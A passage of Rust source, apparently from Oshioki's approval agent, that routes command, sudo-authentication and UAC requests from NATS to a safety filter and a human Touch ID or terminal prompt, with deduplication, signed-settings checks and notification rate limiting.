            oshioki_enclave::install_notifications(|_view_id| {
                oshioki_enclave::open_ledger();
            });
        }
    }
    let admission = Arc::new(admission);
    tokio::spawn(serve_socket(
        socket,
        Arc::clone(&identity),
        Arc::clone(&decider),
        Arc::clone(&admission),
    ));
    if let Some(dir) = identity_path.parent() {
        tokio::spawn(direct::supervise(direct::Service::new(
            dir,
            Arc::clone(&identity),
            Arc::clone(&decider),
            Arc::clone(&admission),
        )));
    }
    loop {
        let message = tokio::select! {
            () = &mut stdin_closed => bail!(
                "stdin is closed, so no approval prompt can be answered and every request \
                 would wait out its deadline; run the agent on a terminal"
            ),
            message = async {
                match requests.as_mut() {
                    Some((_, subscription)) => subscription.next().await,
                    None => std::future::pending().await,
                }
            } => message.context("request stream closed")?,
        };
        dispatch_nats_request(
            message.subject.as_str(),
            &message.payload,
            &identity,
            &decider,
            requests.as_ref().map(|(nats, _)| nats.clone()),
            &admission,
        );
    }
}

#[cfg(target_os = "macos")]
fn start_ledger_views(
    identity: &Identity,
    identity_path: &std::path::Path,
    ledger: Option<Ledger>,
    auto: bool,
) -> Option<Arc<Gate>> {
    let gate = Arc::new(Gate::default());
    let supported = identity.signer_kind() == SignerKind::Enclave && !auto;
    let agent = oshioki_agent::ledger_ui::Agent::new(
        gate.clone(),
        identity_path.to_owned(),
        identity.fingerprint(),
    );
    let ledger = supported.then_some(ledger).flatten();
    start_ledger_socket(identity_path.to_owned(), agent.clone(), ledger.clone());
    oshioki_agent::ledger_ui::start_window(agent, ledger, identity.signer_kind(), auto);
    supported.then_some(gate)
}

#[cfg(target_os = "macos")]
fn start_ledger_socket(
    identity_path: PathBuf,
    agent: oshioki_agent::ledger_ui::Agent,
    ledger: Option<Ledger>,
) {
    tokio::spawn(async move {
        let path = identity_path.with_file_name(oshioki_agent::ledger_ui::SOCKET);
        if let Ok(Ok(listener)) = tokio::task::spawn_blocking(move || bind_socket(&path)).await {
            oshioki_agent::ledger_ui::serve(listener, agent, ledger).await;
        } else {
            warn!(kind = "bind", "history viewer socket disabled");
        }
    });
}

/// The merged inbound subscription: command approval, contextual sudo
/// authentication, and Windows UAC elevation arrive on separate subject trees.
/// Hardware-only lanes are absent on a device that may never answer them.
type Lane = futures::stream::SelectAll<async_nats::Subscriber>;

fn lane(
    requests: async_nats::Subscriber,
    authentications: Option<async_nats::Subscriber>,
    uac: Option<async_nats::Subscriber>,
) -> Lane {
    let mut all = futures::stream::SelectAll::new();
    all.push(requests);
    if let Some(sub) = authentications {
        all.push(sub);
    }
    if let Some(sub) = uac {
        all.push(sub);
    }
    all
}

/// Reads only the envelope's `type` tag, so one delivery can be routed to a
/// lane before anything decides how to parse the rest of it.
///
/// The legacy command envelope carries no `type` field at all, so `None`
/// means the command lane and nothing else has to change to keep it working.
#[derive(serde::Deserialize)]
struct EnvelopeTypeV1 {
    #[serde(rename = "type")]
    message_type: Option<String>,
}

/// Routes one delivery to its lane after verifying the NATS subject matches
/// the envelope type tag (preventing cross-lane smuggling).
fn dispatch_nats_request(
    subject: &str,
    payload: &[u8],
    identity: &Arc<Identity>,
    decider: &Arc<Decider>,
    nats: Option<async_nats::Client>,
    admission: &RequestAdmission,
) {
    if payload.len() > oshioki_protocol::v1::MAX_ENVELOPE_BYTES {
        return;
    }
    let envelope_type = match serde_json::from_slice::<EnvelopeTypeV1>(payload) {
        Ok(parsed) => parsed.message_type,
        Err(error) => {
            warn!(
                error = %escape_for_terminal(&error.to_string()),
                "ignoring malformed request"
            );
            return;
        }
    };
    match (subject, envelope_type.as_deref()) {
        (s, None) if s.starts_with("oshioki.request.") => {
            dispatch_nats_command(subject, payload, identity, decider, nats, admission);
        }
        (s, Some(t)) if s.starts_with("oshioki.auth.") && t == AUTH_ENVELOPE_TYPE => {
            dispatch_nats_authentication(subject, payload, identity, decider, nats, admission);
        }
        (s, Some(t)) if s.starts_with("oshioki.uac.") && t == UAC_ENVELOPE_TYPE => {
            dispatch_nats_uac(subject, payload, identity, decider, nats, admission);
        }
        _ => {
            warn!(
                subject = %escape_for_terminal(subject),
                envelope_type = %escape_for_terminal(envelope_type.as_deref().unwrap_or("<none>")),
                "ignoring envelope whose type does not match its NATS subject lane"
            );
        }
    }
}

/// Decodes and admits one NATS delivery. Admission happens before opening the
/// sealed body, so a deferred delivery does no crypto work until admitted.
fn dispatch_nats_command(
    subject: &str,
    payload: &[u8],
    identity: &Arc<Identity>,
    decider: &Arc<Decider>,
    nats: Option<async_nats::Client>,
    admission: &RequestAdmission,
) {
    let envelope: RequestEnvelopeV1 = match serde_json::from_slice(payload) {
        Ok(envelope) => envelope,
        Err(error) => {
            warn!(
                error = %escape_for_terminal(&error.to_string()),
                "ignoring malformed request"
            );
            return;
        }
    };
    let Some((permit, slot)) = admission.reserve_network(&envelope.host) else {
        admission.defer_network(subject, payload, identity, decider, nats);
        return;
    };
    let opened = match identity.open_request(&envelope) {
        Ok(Some(opened)) => opened,
        Ok(None) => return,
        Err(error) => {
            warn!(
                request_id = %escape_for_terminal(&envelope.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "ignoring request"
            );
            return;
        }
    };
    let payload_hash = payload_hash(&opened.raw);
    let claim = permit.claim(&envelope.request_id, payload_hash);
    if matches!(claim, Claim::Duplicate) {
        warn!(
            request_id = %escape_for_terminal(&envelope.request_id),
            "discarding duplicate request"
        );
        return;
    }
    let identity = Arc::clone(identity);
    let decider = Arc::clone(decider);
    let recorder = admission.recorder.clone();
    let state_dir = admission.state_dir.clone();
    let settings_generation = Arc::clone(&admission.settings_generation);
    tokio::spawn(async move {
        let _slot = slot;
        let mut receipt = recorder.follow(
            ClaimedRequest::Command(&opened),
            payload_hash,
            Transport::Nats,
            matches!(claim, Claim::Owner(_)),
        );
        if let Some(nats) = &nats
            && let Err(error) = publish_alive(nats, &opened.request.request_id).await
        {
            warn!(
                request_id = %escape_for_terminal(&opened.request.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "native liveness acknowledgement failed; approval prompt suppressed"
            );
            return;
        }
        let verdict = resolve_command_claim(
            claim,
            &identity,
            &decider,
            &opened,
            payload_hash,
            state_dir.as_deref(),
            &settings_generation,
            false,
            &mut receipt,
        )
        .await;
        let result = match verdict {
            Ok(Some(decision)) => {
                if let Some(nats) = nats {
                    let published = publish(&nats, &opened.request, decision).await;
                    receipt.delivered(published.is_ok());
                    published
                } else {
                    Ok(())
                }
            }
            Ok(None) => Ok(()),
            Err(error) => Err(error),
        };
        if let Err(error) = result {
            warn!(
                request_id = %escape_for_terminal(&opened.request.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "decision failed"
            );
        }
    });
}

/// Drives one claimed command request to the answer this lane delivers.
///
/// The owner runs the decider once and records what it produced. A delivery
/// that attached to that claim relays the owner's answer on its own
/// transport instead of raising a second prompt, and one whose owner died
/// without answering takes the claim over: a request nobody answered is
/// still unanswered, and this is what keeps the hook's socket-to-NATS
/// fallback answerable after a late acknowledgement (#64).
#[allow(clippy::too_many_lines, clippy::too_many_arguments)]
async fn resolve_command_claim(
    claim: Claim,
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedRequest,
    payload_hash: [u8; 32],
    state_dir: Option<&Path>,
    settings_generation: &std::sync::atomic::AtomicU64,
    is_local_socket: bool,
    receipt: &mut PendingReceipt<'_>,
) -> Result<Option<DecisionV1>> {
    // Each turn of this loop either ends with an answer or hands the claim on.
    // Taking a claim over needs the previous owner to have died holding it, so
    // the loop cannot spin: it follows the request, it does not retry it.
    let mut claim = claim;
    let mut lease = loop {
        match claim {
            Claim::Duplicate => return Ok(None),
            Claim::Owner(lease) => break lease,
            Claim::Attach(mut waiter) => {
                claim = match waiter.wait(opened.request.expires_at).await {
                    Relay::Answer(outcome) => {
                        return Ok(match outcome.as_ref() {
                            RequestOutcome::Command(decision) => Some(decision.as_ref().clone()),
                            // The two lanes claim under separate keys, so an
                            // authentication answer can never surface here;
                            // relaying nothing is the only safe reading of one
                            // that did.
                            RequestOutcome::Authentication(_)
                            | RequestOutcome::WindowsUac(_)
                            | RequestOutcome::Unanswered => None,
                        });
                    }
                    Relay::Expired => return Ok(None),
                    // The owner died holding the request. Whoever holds it now
                    // — this lane, or a delivery that got there first — is the
                    // one this lane waits on, so no transport is left
                    // unanswered.
                    Relay::Abandoned => waiter.reclaim(&opened.request.request_id, payload_hash),
                };
            }
        }
    };
    receipt.owns_claim();
    // Too late to ask, which `decide` reports as an error like any other.
    if opened.request.expires_at <= now() {
        receipt.ended(ReceiptOutcome::Expired);
    }

    // Read and verify safety-filter.json + openers.json in a single pass
    // (eliminating verify-then-read TOCTOU). Never swallow config parse or
    // signature errors silently: surface an amber warning strip so tampered,
    // deleted, rolled-back, or unreadable settings are visible to the human.
    let (verified_settings, filter_config, mut initial_filter) = match state_dir {
        Some(dir) => match load_verified_settings_once(dir, identity, settings_generation) {
            VerifiedSettingsRead::Unconfigured => (None, None, PromptFilterState::None),
            VerifiedSettingsRead::Verified {
                settings,
                filter_cfg,
            } => (Some(settings), filter_cfg, PromptFilterState::None),
            VerifiedSettingsRead::Tampered => {
                warn!(
                    request_id = %escape_for_terminal(&opened.request.request_id),
                    "safety filter settings failed signature verification; ignoring untrusted config"
                );
                (
                    None,
                    None,
                    PromptFilterState::Unavailable {
                        filter_name: "Safety filter".to_owned(),
                        detail: "Settings were modified outside Oshioki; re-save in Preferences."
                            .to_owned(),
                    },
                )
            }
            VerifiedSettingsRead::Unreadable { settings, error } => {
                warn!(
                    request_id = %escape_for_terminal(&opened.request.request_id),
                    error = %escape_for_terminal(&error),
                    "safety filter config could not be loaded"
                );
                (
                    Some(settings),
                    None,
                    PromptFilterState::Unavailable {
                        filter_name: "Safety filter".to_owned(),
                        detail: "Safety filter config is unreadable; check Preferences.".to_owned(),
                    },
                )
            }
        },
        None => (None, None, PromptFilterState::None),
    };
    let raw_policy = filter_config
        .as_ref()
        .map_or(oshioki_agent::safety_filter::FilterPolicy::Off, |cfg| {
            cfg.policy_for_host(&opened.request.host)
        });
    let effective_policy = match raw_policy {
        oshioki_agent::safety_filter::FilterPolicy::AutoDeny
            if !opened.request.supports_filter_deny =>
        {
            oshioki_agent::safety_filter::FilterPolicy::Annotate
        }
        other => other,
    };

    if effective_policy == oshioki_agent::safety_filter::FilterPolicy::AutoDeny
        && let Some(config) = &filter_config
        && let Some(remaining) = remaining_until(opened.request.expires_at)
    {
        let cancel = Arc::new(std::sync::atomic::AtomicBool::new(false));
        let eval_result = tokio::time::timeout(
            remaining,
            oshioki_agent::safety_filter::evaluate_with_options(
                config,
                &opened.request,
                Some(Arc::clone(&cancel)),
                None,
            ),
        )
        .await;
        match eval_result {
            Ok(Ok(eval))
                if eval.verdict == oshioki_agent::safety_filter::FilterVerdict::Deny
                    && opened.request.expires_at > now() =>
            {
                let filter_name = eval.filter_name.clone();
                // Only deterministic Oshioki-formatted feedback (Jev) is sent
                // verbatim over FilterDenyV1. Free-text LLM/command/HTTP
                // adapter text stays in the approver's local Ledger so a
                // misconfigured or prompt-injected filter can never leak
                // approver data to the requester.
                let wire_feedback = if eval.deterministic {
                    eval.feedback
                        .as_deref()
                        .unwrap_or(eval.summary.as_str())
                        .to_owned()
                } else {
                    format!(
                        "Refused by safety filter ({filter_name}). Review the command, target paths, and OSHIOKI_REASON before retrying."
                    )
                };
                match identity.filter_deny(opened, &filter_name, &wire_feedback) {
                    Ok(decision) => {
                        receipt.set_filter(eval);
                        let view_id = receipt.view_id();
                        let outcome = ReceiptOutcome::AutoDenied;
                        lease.answered(RequestOutcome::Command(Box::new(decision.clone())));
                        receipt.ended(outcome);
                        notify_auto_denied(
                            &opened.request.command,
                            &opened.request.host,
                            &filter_name,
                            view_id,
                        );
                        return Ok(Some(decision));
                    }
                    Err(error) => {
                        warn!(
                            request_id = %escape_for_terminal(&opened.request.request_id),
                            error = %escape_for_terminal(&error.to_string()),
                            "failed to authenticate filter-deny decision; falling back to human approval"
                        );
                        receipt.set_filter(eval.clone());
                        initial_filter = PromptFilterState::Evaluated(eval);
                    }
                }
            }
            Ok(Ok(eval)) => {
                receipt.set_filter(eval.clone());
                initial_filter = PromptFilterState::Evaluated(eval);
            }
            Ok(Err(error)) => {
                warn!(
                    request_id = %escape_for_terminal(&opened.request.request_id),
                    error = %escape_for_terminal(&error.to_string()),
                    "safety filter check unavailable; continuing to human approval"
                );
                initial_filter = PromptFilterState::Unavailable {
                    filter_name: config.filter.name.clone(),
                    detail: "Safety filter unavailable; review carefully.".to_owned(),
                };
            }
            Err(_) => {
                cancel.store(true, std::sync::atomic::Ordering::Release);
                warn!(
                    request_id = %escape_for_terminal(&opened.request.request_id),
                    "safety filter exceeded request deadline"
                );
            }
        }
    } else if effective_policy == oshioki_agent::safety_filter::FilterPolicy::Annotate
        && let Some(config) = filter_config.clone()
        && opened.request.expires_at > now()
    {
        initial_filter = PromptFilterState::AnnotateAsync(config);
    }

    let async_eval_slot = Arc::new(StdMutex::new(None));
    let prompt_context = CommandPromptContext {
        verified_settings,
        is_local_socket,
        filter: initial_filter,
        async_eval_slot: Arc::clone(&async_eval_slot),
    };

    let local = match lease.readiness(opened.request.expires_at).await {
        ApprovalReady::Unreviewed => LocalOutcome::Unreviewed,
        ApprovalReady::Expired => LocalOutcome::Expired,
        ApprovalReady::Prompt => {
            decide_with_context(
                identity,
                decider,
                opened,
                lease.approval.as_ref(),
                prompt_context,
            )
            .await?
        }
    };
    if let Ok(mut guard) = async_eval_slot.lock()
        && let Some(eval) = guard.take()
    {
        receipt.set_filter(eval);
    }
    let outcome = (&local).into();
    let decision = local.into_signed();
    lease.answered(match &decision {
        Some(decision) => RequestOutcome::Command(Box::new(decision.clone())),
        None => RequestOutcome::Unanswered,
    });
    receipt.ended(outcome);
    Ok(decision)
}

enum VerifiedSettingsRead {
    Unconfigured,
    Verified {
        settings: VerifiedSettingsBytes,
        filter_cfg: Option<oshioki_agent::safety_filter::SafetyFilterConfig>,
    },
    Tampered,
    Unreadable {
        settings: VerifiedSettingsBytes,
        error: String,
    },
}

fn load_verified_settings_once(
    dir: &Path,
    identity: &Identity,
    settings_generation: &std::sync::atomic::AtomicU64,
) -> VerifiedSettingsRead {
    let min_gen = settings_generation.load(std::sync::atomic::Ordering::Acquire);
    match identity.load_verified_settings(dir, min_gen) {
        LoadedSettings::Unconfigured => VerifiedSettingsRead::Unconfigured,
        LoadedSettings::Untrusted => VerifiedSettingsRead::Tampered,
        LoadedSettings::Verified(bytes) | LoadedSettings::UnsignedSoftware(bytes) => {
            if bytes.generation > min_gen {
                settings_generation
                    .fetch_max(bytes.generation, std::sync::atomic::Ordering::AcqRel);
                oshioki_agent::write_settings_generation_floor(
                    &identity.fingerprint(),
                    bytes.generation,
                );
            }
            match bytes.filter_bytes.as_deref() {
                None => VerifiedSettingsRead::Verified {
                    settings: bytes,
                    filter_cfg: None,
                },
                Some(raw) => {
                    match oshioki_agent::safety_filter::SafetyFilterConfig::from_verified_bytes(raw)
                    {
                        Ok(cfg) => VerifiedSettingsRead::Verified {
                            settings: bytes,
                            filter_cfg: Some(cfg),
                        },
                        Err(error) => VerifiedSettingsRead::Unreadable {
                            settings: bytes,
                            error: format!("{error:#}"),
                        },
                    }
                }
            }
        }
    }
}

#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
#[derive(Default)]
enum PromptFilterState {
    #[default]
    None,
    Evaluated(oshioki_agent::safety_filter::FilterEvaluation),
    Unavailable {
        filter_name: String,
        detail: String,
    },
    AnnotateAsync(oshioki_agent::safety_filter::SafetyFilterConfig),
}

#[cfg_attr(not(target_os = "macos"), allow(dead_code))]
#[derive(Default)]
struct CommandPromptContext {
    verified_settings: Option<VerifiedSettingsBytes>,
    is_local_socket: bool,
    filter: PromptFilterState,
    async_eval_slot: Arc<StdMutex<Option<oshioki_agent::safety_filter::FilterEvaluation>>>,
}

#[cfg(target_os = "macos")]
fn truncate_notification_token(value: &str, max_chars: usize) -> String {
    let escaped = escape_for_terminal(value);
    let mut out: String = escaped.chars().take(max_chars).collect();
    if escaped.chars().count() > max_chars {
        out.push('…');
    }
    out
}

fn notify_auto_denied(command: &str, host: &str, filter_name: &str, view_id: u64) {
    #[cfg(target_os = "macos")]
    {
        use std::collections::VecDeque;
        use std::sync::OnceLock;
        const COOLDOWN: Duration = Duration::from_secs(5);
        const GLOBAL_WINDOW: Duration = Duration::from_secs(10);
        const GLOBAL_MAX_PER_WINDOW: usize = 3;

        struct NotificationLimiter {
            per_key: HashMap<(String, String), Instant>,
            recent_all: VecDeque<Instant>,
        }

        static LIMITER: OnceLock<StdMutex<NotificationLimiter>> = OnceLock::new();

        let exec_base = Path::new(command)
            .file_name()
            .and_then(|name| name.to_str())
            .filter(|name| !name.is_empty())
            .unwrap_or("command");
        let host_label = truncate_notification_token(host, 48);
        let cmd_label = truncate_notification_token(exec_base, 64);
        let filter_label = truncate_notification_token(filter_name, 32);

        let key = (host_label.clone(), cmd_label.clone());
        let now_instant = Instant::now();
        let limiter = LIMITER.get_or_init(|| {
            StdMutex::new(NotificationLimiter {
                per_key: HashMap::new(),
                recent_all: VecDeque::new(),
            })
        });
        if let Ok(mut guard) = limiter.lock() {
            if let Some(prev) = guard.per_key.get(&key)
                && now_instant.saturating_duration_since(*prev) < COOLDOWN
            {
                return;
            }
            while guard
                .recent_all
                .front()
                .is_some_and(|ts| now_instant.saturating_duration_since(*ts) >= GLOBAL_WINDOW)
            {
                let _ = guard.recent_all.pop_front();
            }
            if guard.recent_all.len() >= GLOBAL_MAX_PER_WINDOW {
                return;
            }
            if guard.per_key.len() >= 64 {
                guard
                    .per_key
                    .retain(|_, ts| now_instant.saturating_duration_since(*ts) < COOLDOWN);
            }
            guard.per_key.insert(key, now_instant);
            guard.recent_all.push_back(now_instant);
        }

        let mut digest = Sha256::new();
        digest.update(host.as_bytes());
        digest.update([0]);
        digest.update(exec_base.as_bytes());
        let coalesce_id = format!("oshioki-autodenied-{:x}", digest.finalize())[..35].to_owned();
        let title = format!("Auto-denied sudo on {host_label}");
        let body = format!("{cmd_label} blocked by {filter_label}. Click to open Oshioki.");
        oshioki_enclave::post_auto_deny_notification(&coalesce_id, &title, &body, view_id);
    }
    #[cfg(not(target_os = "macos"))]
    {
        let _ = (command, host, filter_name, view_id);
    }
}

/// Decodes and admits one contextual sudo authentication delivery. It mirrors
/// [`dispatch_nats_command`] with two differences that are the point of the
/// lane: a software identity never answers, and there is no denial to
/// publish — a skipped prompt publishes nothing and the host falls back to
/// asking for a password.
fn dispatch_nats_authentication(
    subject: &str,
    payload: &[u8],
    identity: &Arc<Identity>,
    decider: &Arc<Decider>,
    nats: Option<async_nats::Client>,
    admission: &RequestAdmission,
) {
    let envelope: AuthEnvelopeV1 = match serde_json::from_slice(payload) {
        Ok(envelope) => envelope,
        Err(error) => {
            warn!(
                error = %escape_for_terminal(&error.to_string()),
                "ignoring malformed authentication request"
            );
            return;
        }
    };
    // Checked before admission and before any crypto: a software key cannot
    // produce an assurance this lane accepts, so the honest answer is to say
    // nothing and let the host ask for a password.
    if !identity_may_authenticate(identity, &envelope.request_id) {
        return;
    }
    let Some((permit, slot)) = admission.reserve_network(&envelope.host) else {
        admission.defer_network(subject, payload, identity, decider, nats);
        return;
    };
    let opened = match identity.open_auth_request(&envelope) {
        Ok(Some(opened)) => opened,
        Ok(None) => return,
        Err(error) => {
            warn!(
                request_id = %escape_for_terminal(&envelope.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "ignoring authentication request"
            );
            return;
        }
    };
    let payload_hash = payload_hash(&opened.raw);
    let claim = permit.claim(&auth_dedupe_key(&envelope.request_id), payload_hash);
    if matches!(claim, Claim::Duplicate) {
        warn!(
            request_id = %escape_for_terminal(&envelope.request_id),
            "discarding duplicate authentication request"
        );
        return;
    }
    let identity = Arc::clone(identity);
    let decider = Arc::clone(decider);
    let recorder = admission.recorder.clone();
    let state_dir = admission.state_dir.clone();
    let settings_generation = Arc::clone(&admission.settings_generation);
    tokio::spawn(async move {
        let _slot = slot;
        let mut receipt = recorder.follow(
            ClaimedRequest::Authentication(&opened),
            payload_hash,
            Transport::Nats,
            matches!(claim, Claim::Owner(_)),
        );
        if let Some(nats) = &nats
            && let Err(error) = publish_alive(nats, &opened.request.request_id).await
        {
            warn!(
                request_id = %escape_for_terminal(&opened.request.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "native liveness acknowledgement failed; authentication prompt suppressed"
            );
            return;
        }
        let assertion = resolve_authentication_claim_with_state(
            claim,
            &identity,
            &decider,
            &opened,
            payload_hash,
            state_dir.as_deref(),
            &settings_generation,
            false,
            &mut receipt,
        )
        .await;
        let result = match assertion {
            Ok(Some(decision)) => match nats {
                Some(nats) => {
                    let published = publish_authentication(&nats, &opened.request, decision).await;
                    receipt.delivered(published.is_ok());
                    published
                }
                None => Ok(()),
            },
            Ok(None) => Ok(()),
            Err(error) => Err(error),
        };
        if let Err(error) = result {
            warn!(
                request_id = %escape_for_terminal(&opened.request.request_id),
                error = %escape_for_terminal(&error.to_string()),
                "authentication decision failed"
            );
        }
    });
}

/// The authentication lane's half of [`resolve_command_claim`], with the
/// same rule: one prompt per request, whatever carried it, and a request an
/// abandoned lane never answered stays answerable.
#[cfg(test)]
async fn resolve_authentication_claim(
    claim: Claim,
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedAuthRequestV1,
    payload_hash: [u8; 32],
    receipt: &mut PendingReceipt<'_>,
) -> Result<Option<AuthDecisionV1>> {
    let settings_generation = std::sync::atomic::AtomicU64::new(0);
    resolve_authentication_claim_with_state(
        claim,
        identity,
        decider,
        opened,
        payload_hash,
        None,
        &settings_generation,
        false,
        receipt,
    )
    .await
}

#[allow(clippy::too_many_arguments)]
async fn resolve_authentication_claim_with_state(
    claim: Claim,
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedAuthRequestV1,
    payload_hash: [u8; 32],
    state_dir: Option<&Path>,
    settings_generation: &std::sync::atomic::AtomicU64,
    is_local_socket: bool,
    receipt: &mut PendingReceipt<'_>,
) -> Result<Option<AuthDecisionV1>> {
    let mut claim = claim;
    let mut lease = loop {
        match claim {
            Claim::Duplicate => return Ok(None),
            Claim::Owner(lease) => break lease,
            Claim::Attach(mut waiter) => {
                claim = match waiter.wait(opened.request.expires_at).await {
                    Relay::Answer(outcome) => {
                        return Ok(match outcome.as_ref() {
                            RequestOutcome::Authentication(decision) => {
                                Some(decision.as_ref().clone())
                            }
                            RequestOutcome::Command(_)
                            | RequestOutcome::WindowsUac(_)
                            | RequestOutcome::Unanswered => None,
                        });
                    }
                    Relay::Expired => return Ok(None),
                    Relay::Abandoned => {
                        waiter.reclaim(&auth_dedupe_key(&opened.request.request_id), payload_hash)
                    }
                };
            }
        }
    };
    receipt.owns_claim();
    // As in `resolve_command_claim`.
    if opened.request.expires_at <= now() {
        receipt.ended(ReceiptOutcome::Expired);
    }
    let verified_settings = state_dir.and_then(|dir| {
        match load_verified_settings_once(dir, identity, settings_generation) {
            VerifiedSettingsRead::Verified { settings, .. }
            | VerifiedSettingsRead::Unreadable { settings, .. } => Some(settings),
            VerifiedSettingsRead::Unconfigured | VerifiedSettingsRead::Tampered => None,
        }
    });
    let local = match lease.readiness(opened.request.expires_at).await {
        ApprovalReady::Unreviewed => LocalOutcome::Unreviewed,
        ApprovalReady::Expired => LocalOutcome::Expired,
        ApprovalReady::Prompt => {
            decide_authentication_with_state(
                identity,
                decider,
                opened,
                lease.approval.as_ref(),
                verified_settings.as_ref(),
                is_local_socket,
            )
            .await?
        }
    };
    let outcome = (&local).into();
    let decision = local.into_signed();
    lease.answered(match &decision {
        Some(decision) => RequestOutcome::Authentication(Box::new(decision.clone())),
        None => RequestOutcome::Unanswered,
    });
    receipt.ended(outcome);
    Ok(decision)
}

/// The dedupe key for one authentication request.
///
/// Namespaced away from the command lane's bare request id. The two lanes
/// mint ids independently, so a command envelope carrying the same id must
/// not be able to consume an authentication's one-shot claim (or the other
/// way round) and make the real request look like a replay.
fn auth_dedupe_key(request_id: &str) -> String {
    format!("auth:{request_id}")
}

/// Whether this identity's key may answer an authentication request at all.
/// Only a hardware-backed signer may; a software one is refused here, with a
/// log line, even if the envelope somehow named its fingerprint.
fn identity_may_authenticate(identity: &Identity, request_id: &str) -> bool {
    if identity.device_kind() == DeviceKindV1::SecureEnclave {
        return true;
    }
    warn!(
        request_id = %escape_for_terminal(request_id),
        "ignoring authentication request: this device holds a software key, which cannot \
         answer a sudo authentication"
    );
    false
}

/// Answers one opened authentication request. Anything but a signed outcome
/// means no assertion was produced — the request expired, the operator skipped
/// the prompt, or the sheet was dismissed — and the caller publishes nothing.
///
/// There is no negative answer to publish. A refusal on this lane is silence:
/// the host's PAM stack then asks for a password, which is the outcome the
/// operator wanted. A signed "no" would only add a way to turn a request
/// nobody read into a failure nobody chose.
#[cfg(test)]
async fn decide_authentication(
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedAuthRequestV1,
    approval: Option<&PendingApproval>,
) -> Result<LocalOutcome<AuthDecisionV1>> {
    decide_authentication_with_state(identity, decider, opened, approval, None, false).await
}

async fn decide_authentication_with_state(
    identity: &Arc<Identity>,
    decider: &Decider,
    opened: &OpenedAuthRequestV1,
    #[cfg_attr(not(target_os = "macos"), allow(unused_variables))] approval: Option<
        &PendingApproval,
    >,
    #[cfg_attr(not(target_os = "macos"), allow(unused_variables))] verified_settings: Option<
        &VerifiedSettingsBytes,
    >,
    #[cfg_attr(not(target_os = "macos"), allow(unused_variables))] is_local_socket: bool,
) -> Result<LocalOutcome<AuthDecisionV1>> {
    let request = &opened.request;
    if request.expires_at <= now() {
        bail!("authentication request already expired");
    }
    match decider {
        #[cfg(target_os = "macos")]
        Decider::TouchId(prompt) => {
            mac::authenticate_with_state(
                prompt,
                identity,
                opened,
                approval,
                verified_settings,
                is_local_socket,
            )
            .await
        }
        // Decision: `run --auto` does not answer this lane, in either
        // direction. The flag exists so end-to-end tests can drive the
        // command lane without a human, and its `deny` arm has no meaning
        // here at all. Auto-authenticating sudo would hand every process on
        // the host a passwordless root prompt, which is the one thing this
        // lane exists to prevent; an unattended host falls back to the
        // password path instead.
        Decider::Auto(_) => {
            warn!(
                request_id = %escape_for_terminal(&request.request_id),
                "ignoring authentication request: --auto never answers a sudo authentication"
            );
            Ok(LocalOutcome::Failed)
        }
        Decider::Prompt(prompter) => {
            let summary = format!(
                "{}  #{}\n",
                authentication_summary(request),
                request_digest(&opened.raw)
            );
            let unanswered = match prompter
                .ask_authentication(&request.request_id, &summary, request.expires_at)
                .await?
            {
                AuthenticationAnswer::Authenticate => {
                    return Ok(LocalOutcome::Signed(identity.authenticate(
                        opened,
                        &authentication_reason_for_raw(request, &opened.raw),
                    )?));
                }
                AuthenticationAnswer::Skipped => LocalOutcome::Dismissed,
                AuthenticationAnswer::Expired => LocalOutcome::Expired,
            };
            info!(
                request_id = %escape_for_terminal(&request.request_id),
                host = %escape_for_terminal(&request.trusted.host),
                "authentication request was not answered"
            );
            Ok(unanswered)
        }
    }
}

/// What the operator reads before authenticating: who is being authenticated
/// for what, on which host, and the invocation that was submitted with the
/// request.
///
/// The invocation is display context, never a claim about what sudo will
/// finally run — PAM does not know that yet — so its status is shown as it
/// is, including when it is missing or cut short.
fn authentication_summary(request: &AuthRequestV1) -> String {
    use oshioki_protocol::AuthInvocationV1;
    let trusted = &request.trusted;
    let submitted = &request.submitted;
    let (command, cwd) = match &submitted.invocation {
        AuthInvocationV1::Available { command, cwd, .. } => (Some(command), Some(cwd)),
        AuthInvocationV1::Truncated { command, cwd, .. } => (command.as_ref(), cwd.as_ref()),
        AuthInvocationV1::Unavailable => (None, None),
    };
    let mut summary = format!(
        "Authenticate sudo on {} for {} (uid {}) (invoked by {}, {}, tty {})\n  invocation: {}\n",
        escape_for_terminal(&trusted.host),
        escape_for_terminal(&trusted.pam_user),
        trusted.pam_uid,
        escape_for_terminal(&invoking_user_label(request)),
        escape_for_terminal(&trusted.service),
        escape_for_terminal(trusted.tty.as_deref().unwrap_or("unknown")),
        escape_for_terminal(&invocation_label(&submitted.invocation)),
    );
    for (label, value) in [
        ("submitted command", command),
        ("cwd", cwd),
        ("session", submitted.session.as_ref()),
        ("agent", submitted.agent_label.as_ref()),
        ("agent says (unverified)", submitted.reason.as_ref()),
    ] {
        if let Some(value) = value {
            use std::fmt::Write as _;
            let _ = writeln!(summary, "  {label}: {}", escape_for_terminal(value));
        }
    }
    summary
}

fn authentication_reason_for_raw(request: &AuthRequestV1, raw: &[u8]) -> String {
    use std::fmt::Write as _;
    let trusted = &request.trusted;
    let short = |value: &str, limit| truncate_chars(&escape_for_terminal(value), limit);
    let mut head = format!(
        "authenticate sudo: {}@{} uid {}",
        short(&trusted.pam_user, 14),
        short(&trusted.host, 16),
        trusted.pam_uid
    );
    if trusted.invoking_uid != trusted.pam_uid
        || trusted.invoking_user.as_ref() != Some(&trusted.pam_user)
    {
        let caller = trusted
            .invoking_user
            .as_deref()
            .map(|name| format!("{} ", short(name, 12)))
            .unwrap_or_default();
        let _ = write!(head, " by {caller}uid {}", trusted.invoking_uid);
    }
    let service = short(&trusted.service, 12);
    let tty = short(trusted.tty.as_deref().unwrap_or("unknown"), 16);
    sheet_reason(
        &format!("{head} {service} tty {tty}"),
        &escape_for_terminal(&invocation_label(&request.submitted.invocation)),
        None,
        request.submitted.session.is_some()
            || request.submitted.agent_label.is_some()
            || !matches!(
                request.submitted.invocation,
                oshioki_protocol::AuthInvocationV1::Unavailable
            ),
        raw,
    )
}

#[cfg(test)]
fn authentication_reason(request: &AuthRequestV1) -> String {
    authentication_reason_for_raw(request, &request.raw_json().unwrap())
}

/// Publishes one authentication assertion on the shared verdict subject the
